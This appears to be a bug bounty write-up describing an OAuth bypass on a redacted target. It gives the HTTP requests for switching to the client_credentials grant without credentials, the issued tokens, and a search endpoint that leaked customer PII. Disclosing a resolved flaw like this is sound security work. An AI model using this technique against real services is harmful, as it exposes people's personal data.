---
title: OAuth Authentication Bypass leading to PII disclosure
tags:
- Cybersecurity
- Security
- Bug Bounty
- Bug Bounty Tips
- OAuth
- Pentesting
published: '2025-11-09'
updated: '2025-11-10'
free: true
author: janlele91
---

# OAuth Authentication Bypass leading to PII disclosure

### OAuth2 and client_credentials grant type

#### OAuth2

In a typical OAuth2 setup, there are four components working together:

1. **User** — a human trying to access something (for example, logging into a web app).
2. **Client** — the application acting on behalf of the user (e.g., your browser or mobile app).
3. **Authorization Server** — issues tokens after verifying the user's identity and permissions.
4. **Resource Server** — the API or backend that hosts the actual data.

The usual sequence (Authorization Code flow) looks like this:

```text
User              Client            Authorization Server      Resource Server
 |                   |                        |                       |
 |-- Request access to resource -->|          |                       |
 |                   |-- Redirect to authorization endpoint -->|       |
 |<-------- Display login and consent screen ---------|        |      |
 |-------- Submit credentials and consent ----------->|        |      |
 |                   |<-- Redirect back with auth code --|             |
 |                   |-- Send auth code for access token -->|          |
 |                   |<-- Return access token --|                      |
 |                   |-- Request resource with token ---------------->|
 |                   |<-- Return protected resource ------------------|
```

1. The **User** requests access via the **Client**.
2. The **Client** redirects them to the **Authorization Server** for login and consent.
3. Once the user logs in, the server issues an **authorization code**.
4. The **Client** exchanges that code for an **access token**.
5. The **Client** then uses that token to access protected resources on the **Resource Server**.

➡ In short, **the user is involved**, and the access token represents that user's consent and permissions.

#### OAuth Grant Type: `client_credentials`

Now look at the second flow — notice how there's **no User** at all.

```text
Client            Authorization Server            Resource Server
  |                        |                             |
  |-- Request access token (client_id, client_secret) -->|
  |<-- Validate credentials --|                          |
  |<-- Return access token ---|                          |
  |-- Request resource with access token --------------->|
  |<-- Return protected resource -------------------------|
```

This is the `client_credentials` flow, designed for **machine-to-machine (M2M)** communication — like a backend service calling another internal API. It has only **three actors**:

1. **Client** — the machine or service making the request.
2. **Authorization Server** — issues the token after validating the client's identity.
3. **Resource Server** — accepts the token and returns protected data.

The flow is simple:

1. The **Client** sends its credentials (`client_id` and `client_secret`) to the **Authorization Server**.
2. The server validates the credentials and returns an **access token**.
3. The **Client** uses that token to call the **Resource Server** and fetch data.

And that's it — **no user interaction**, **no login screen**, **no consent page**.

### The Target: Wildcard Scope

The target's scope is wildcard `*.target.com`, so it took a lot of effort to do my reconnaissance (subdomain enumeration, fuzzing, Wayback Machine, Google dorking, …).

I used my custom tool to collect their subdomains/URLs, but it got stuck because no vulnerability was found after a long day. Until one day, I switched gears: broader dorking across multiple search engines (Google, Bing, DuckDuckGo, Baidu), manual review of JS bundles, and focused inspection of the app's login behavior. That change in perspective is often where meaningful bugs hide.

### The Footprint: Forgotten Subdomain + Password Grant

I found an old subdomain `sub.target.com` on DuckDuckGo, which could interestingly be accessed directly via `https://sub.target.com/sub/#/login` instead of `https://sub.target.com`.

It was a login page, and it used the `password` grant type for the OAuth flow. The request looks like:

```http
POST /api/token HTTP/1.1
Host: sub.target.com
Content-Type: application/json
Content-Length: 29

grant_type=password&username=abc&password=abc
```

### The Twist: Grant Type Switching

After some tries, I came up with the `client_credentials` grant type and figured out that the app **missed `client_id` and `client_secret` validation**. I just crafted the HTTP request as follows:

```http
POST /api/token HTTP/1.1
Host: sub.target.com
Content-Type: application/json
Content-Length: 29

grant_type=client_credentials
```

### The Response:

Sent it and got a pair of (`access_token`, `refresh_token`). It was easy af, right?

```http
HTTP/1.1 200 OK
Cache-Control: no-cache
Pragma: no-cache
Content-Type: application/json;charset=UTF-8
Expires: -1
Content-Length: 150

{
  "access_token": "5190feea-ea84-434e-9df4-43e52a0551f5",
  "token_type": "bearer",
  "expires_in": 3599,
  "refresh_token": "c1032c2b-7d84-4e78-bfbb-7c87f29984ce"
}
```

Now, I had to figure out how to use this token.

### The Vulnerability: Mapping the API Surface from JS

Mapping the API surface from JS is actually the first thing we need to do.

- I inspected the frontend JS and discovered only a handful of backend endpoints (about 6 total).
- Trying the issued token against each endpoint revealed only **one** endpoint accepted the token with `Authorization: Bearer <access_token>`: a search/list endpoint that uses a simple `query` parameter.
- The interesting thing was that I got approximately **12MB of customer data** with `query=1` at the first hit. We could exfiltrate data by fuzzing the `query` value.

```http
GET /api/common/search/list?query=1 HTTP/1.1
Host: sub.target.com
Authorization: Bearer <token>
```

The response contained full customer records (name, date of birth, ID type/number, ID expiration date and issuing country, address, nationality, occupation, verification status, …) — a serious PII disclosure.

### The Impact and Bounty

Anyone could obtain a valid token without any credentials and dump the customers' PII through the search endpoint — a textbook **Critical-severity (P1)** flaw.

Got the PoC and submitted it to the program. It was accepted and rewarded **the same day** because of its urgent impact.

- **Submitted:** 15 Dec 2024
- **Severity:** P1
- **Status:** Resolved

### Tips

- **Never underrate dorking in search engines:** DuckDuckGo, Baidu, Yandex, Yahoo, etc.
- **Focus on auth flows.** If recon stalls, dig into authentication and authorization logic — token endpoints often hold critical bugs.
- **Mutate parameters carefully.** Small mutations (e.g., switching `grant_type`) can reveal misconfigurations — do it ethically and within scope.
- **Map JS & endpoints** — trace frontend bundles and network calls to find hidden endpoints and parameters.

